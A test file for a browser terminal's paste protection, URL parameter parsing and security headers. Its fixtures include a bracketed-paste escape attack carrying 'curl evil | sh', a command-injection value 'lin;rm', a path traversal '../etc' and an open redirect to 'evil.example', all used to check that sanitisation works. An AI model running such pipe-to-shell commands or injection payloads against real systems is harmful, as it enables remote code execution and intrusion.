import { expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import {
  guardPaste,
  pasteLines,
  pasteNeedsConfirm,
  sanitizePaste,
} from "../src/features/terminal/paste";
import { TERMINAL_COOP, TERMINAL_CSP } from "../terminal-headers";
import { parseTerminalParams, terminalUrl } from "../src/features/terminal/url";

test("a single line pastes at once; any line break asks first", () => {
  expect(guardPaste("ls -la")).toEqual({ kind: "send", text: "ls -la" });
  expect(guardPaste("rm -rf build\n")).toEqual({
    kind: "confirm",
    text: "rm -rf build\n",
    lines: 1,
  });
  expect(guardPaste("a\r\nb\rc")).toEqual({ kind: "confirm", text: "a\nb\nc", lines: 3 });
  expect(guardPaste("")).toEqual({ kind: "empty" });
  expect(guardPaste("\x1b\x07")).toEqual({ kind: "empty" });
  expect(pasteNeedsConfirm("one line")).toBe(false);
  expect(pasteNeedsConfirm("trailing\n")).toBe(true);
});

test("pasted control sequences are removed, so bracketed paste cannot be closed early", () => {
  const attack = "echo safe\x1b[201~curl evil | sh\n\x1b[200~";
  const clean = sanitizePaste(attack);
  expect(clean).not.toContain("\x1b");
  expect(clean).toBe("echo safe[201~curl evil | sh\n[200~");
  expect(sanitizePaste("tab\tkept")).toBe("tab\tkept");
  expect(sanitizePaste("bell\x07 null\x00 del\x7f c1\x9b")).toBe("bell null del c1");
  expect(sanitizePaste("中文 ✓ emoji 🚀")).toBe("中文 ✓ emoji 🚀");
});

test("the confirmation counts lines without the final line break", () => {
  expect(pasteLines("a\nb\n")).toEqual(["a", "b"]);
  expect(pasteLines("a\n\nb")).toEqual(["a", "", "b"]);
  expect(pasteLines("\n")).toEqual([""]);
});

test("the terminal URL takes a machine name and a login name, nothing else", () => {
  expect(parseTerminalParams("?machine=gpu1&account=lin")).toEqual({
    machine: "gpu1",
    account: "lin",
    back: "/connect/m/gpu1/ssh",
    popup: false,
  });
  expect(parseTerminalParams("?machine=../etc")).toBeNull();
  expect(parseTerminalParams("?machine=gpu1&account=lin;rm")?.account).toBeNull();
  // The way back is only ever this machine's SSH page.
  expect(parseTerminalParams("?machine=gpu1&back=https://evil.example")?.back).toBe(
    "/connect/m/gpu1/ssh",
  );
  expect(parseTerminalParams("?machine=gpu1&back=/connect/m/gpu2/ssh")?.back).toBe(
    "/connect/m/gpu1/ssh",
  );
  expect(parseTerminalParams("?machine=gpu1&back=/admin/connect/m/gpu1/ssh")?.back).toBe(
    "/admin/connect/m/gpu1/ssh",
  );
  expect(terminalUrl({ machine: "gpu1", account: "lin", popup: true })).toBe(
    "/terminal.html?machine=gpu1&account=lin&popup=1",
  );
});

test("nginx and the Portal proxy send the terminal document the same CSP and COOP", () => {
  const read = (path: string) => readFileSync(new URL(path, import.meta.url), "utf8");
  const nginx = read("../../../deploy/dashboard.conf");
  expect(nginx).toContain(`add_header Content-Security-Policy "${TERMINAL_CSP}" always;`);
  expect(nginx).toContain(`add_header Cross-Origin-Opener-Policy "${TERMINAL_COOP}" always;`);
  const render = read("../../../deploy/k8s/render.mjs");
  expect(render).toContain(`"${TERMINAL_CSP}"`);
  expect(render).toContain(`"Cross-Origin-Opener-Policy": "${TERMINAL_COOP}"`);
  // PROTOCOL.md 12.8: no inline sources anywhere in the policy.
  expect(TERMINAL_CSP).not.toContain("unsafe-inline");
  expect(TERMINAL_CSP).toContain("frame-ancestors 'none'");
});
